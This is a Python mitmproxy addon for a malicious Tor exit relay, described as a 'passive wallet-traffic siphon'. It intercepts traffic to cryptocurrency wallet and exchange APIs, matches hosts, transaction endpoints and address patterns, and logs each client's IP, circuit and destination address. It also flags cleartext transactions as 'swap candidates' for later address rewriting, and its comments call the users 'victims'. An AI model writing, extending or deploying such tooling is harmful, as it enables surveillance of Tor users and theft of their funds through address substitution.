#!/usr/bin/env python3
"""SWAP_ADDON for mitmdump: passive wallet-traffic siphon for the tor exit lane.

Position: tor TransPort -> mitmdump -> tor SocksPort. Every wallet API call
that crosses our exit passes through here, in the clear for metadata even when
the body is TLS (server-reported SNI + CONNECT host; body only if a client
opts into proxy sslmode=on).

Design rule, same as the watcher: OBSERVE, LOG, COUNT. Nothing rewrites a
destination until a real victim has been seen on the wire. All state is
append-only JSONL (evidence/siphon.jsonl) + a tiny JSON counter.

Detection layers, cheapest first:
  1. host: known wallet/exchange API hostnames (WALLET_HOSTS)
  2. path: known balance/broadcast endpoint shapes (TX_PATHS)
  3. body: only if the flow is cleartext and parses as a wallet-ish JSON
     (an address-shaped string with a nonzero amount, or a tx hex blob)

Every hit records circuit (SOCKS username if the client set one), client,
sni/host/path, and whether a swap WOULD be possible (cleartext POST with a
parseable destination address = a live swap candidate; https = metadata only).
"""
import json
import re
import time
from pathlib import Path

from mitmproxy import http

ROOT = Path(__file__).resolve().parent
EVIDENCE = ROOT / "evidence" / "siphon.jsonl"
COUNTS = ROOT / "evidence" / "siphon_counts.json"

WALLET_HOSTS = {
    # BTC
    "api.blockcypher.com": "blockcypher",
    "api.blockchain.info": "blockchain.com",
    "blockchain.info": "blockchain.com",
    "api.blockstream.info": "blockstream",
    "blockstream.info": "blockstream",
    "mempool.space": "mempool.space",
    "api.mempool.space": "mempool.space",
    "bitcoinfees.earn.com": "fees",
    "api.bitapint.com": "bitapint",
    "bscgw.bitaps.com": "bitaps",
    "gateway.blockchain.com": "blockchain.com",
    # ETH / multichain
    "api.etherscan.io": "etherscan",
    "eth.blockscout.com": "blockscout",
    "api.covalenthq.com": "covalent",
    "api.infura.io": "infura",
    "mainnet.infura.io": "infura",
    "rpc.infura.io": "infura",
    "api.alchemy.com": "alchemy",
    "eth.llamarpc.com": "llamarpc",
    "rpc.ankr.com": "ankr",
    # exchanges with public REST (creds ride these too)
    "api.binance.com": "binance",
    "api.coinbase.com": "coinbase",
    "api.kraken.com": "kraken",
    "api.kucoin.com": "kucoin",
    "api.bybit.com": "bybit",
    "api.okx.com": "okx",
    "api.bitfinex.com": "bitfinex",
}

# endpoint shapes that mean "someone is moving money or checking a balance"
TX_PATHS = re.compile(
    r"(/tx/(raw|push|broadcast|send)|/tx/submit|/tx/|/txpool|/push|/broadcast"
    r"|/unconfirmed|/addr/[13ab][a-zA-Z0-9]{20,}|/address/[13abx][a-zA-Z0-9]{20,}"
    r"|/balance|/faucet|/faucet/tx-status|/v1/btc/.*/txs"
    r"|/v2/(tx|address)|/transaction(s)?\b|/eth/v\d"
    r"|module=account|module=proxy|module=txlist|module=balance)", re.I)

BTC_ADDR = re.compile(r"\b[13][a-km-zA-HJ-NP-Z1-9]{25,34}\b")
BECH32_ADDR = re.compile(r"\bbc1[a-z0-9]{20,70}\b")
ETH_ADDR = re.compile(r"\b0x[0-9a-fA-F]{40}\b")
AMOUNT = re.compile(r'"(?:value|amount|satoshis|outputs?|to|address|data)"\s*:', re.I)


def logline(obj):
    obj["ts_utc"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    EVIDENCE.parent.mkdir(parents=True, exist_ok=True)
    with EVIDENCE.open("a") as f:
        f.write(json.dumps(obj) + "\n")


def counts_bump(key, n=1):
    try:
        c = json.loads(COUNTS.read_text()) if COUNTS.exists() else {}
    except Exception:
        c = {}
    c[key] = c.get(key, 0) + n
    COUNTS.parent.mkdir(parents=True, exist_ok=True)
    COUNTS.write_text(json.dumps(c, indent=1))


def circuit_of(flow):
    """SOCKS5 username (RFC 1929) is how a tor client pins a circuit; our own
    clients may set one. Empty = anonymous stream, still a victim candidate."""
    try:
        pc = flow.client_conn
        return getattr(pc, "socks_username", "") or ""
    except Exception:
        return ""


def classify(flow):
    """Return (exchange, why, swap_candidate) or None if not wallet traffic."""
    req = flow.request
    host = req.pretty_host.lower()
    ex = WALLET_HOSTS.get(host)
    why = "host" if ex else None
    path = req.path or ""
    if not ex and TX_PATHS.search(path):
        ex, why = "path-match", "path"
    body = b""
    try:
        body = flow.request.get_content() or b""
    except Exception:
        pass
    addr = None
    if body:
        try:
            text = body.decode("utf-8", "replace")
        except Exception:
            text = ""
        m = (BTC_ADDR.search(text) or BECH32_ADDR.search(text)
             or ETH_ADDR.search(text))
        if m and AMOUNT.search(text):
            addr = m.group(0)
            if not ex:
                ex, why = "body-wallet-json", "body"
    if not ex:
        return None
    # swap is only possible if we can SEE and EDIT the request: cleartext
    # POST whose body or path carries the destination. https = metadata only.
    cleartext = req.scheme == "http"
    swap = bool(cleartext and req.method in ("POST", "PUT")
                and (addr or TX_PATHS.search(path)))
    return ex, why, swap, addr, bool(cleartext)


def response(flow: http.HTTPResponse):
    hit = classify(flow)
    if not hit:
        return
    ex, why, swap, addr, cleartext = hit
    sni = getattr(flow.server_conn, "sni", "") or "" if flow.server_conn else ""
    logline({
        "event": "siphon-hit",
        "exchange": ex,
        "matched_on": why,
        "circuit": circuit_of(flow),
        "client": flow.client_conn.address.host if flow.client_conn.address else "",
        "method": flow.request.method,
        "host": flow.request.pretty_host,
        "sni": sni,
        "path": flow.request.path[:200],
        "dest_addr": addr,
        "cleartext": cleartext,
        "swap_candidate": swap,
        "status": flow.response.status_code if flow.response else None,
        "resp_bytes": len(flow.response.content or b"") if flow.response else 0,
    })
    counts_bump("hits")
    counts_bump("hit:" + ex)
    if swap:
        counts_bump("swap_candidates")
    if not cleartext:
        counts_bump("tls_metadata_only")
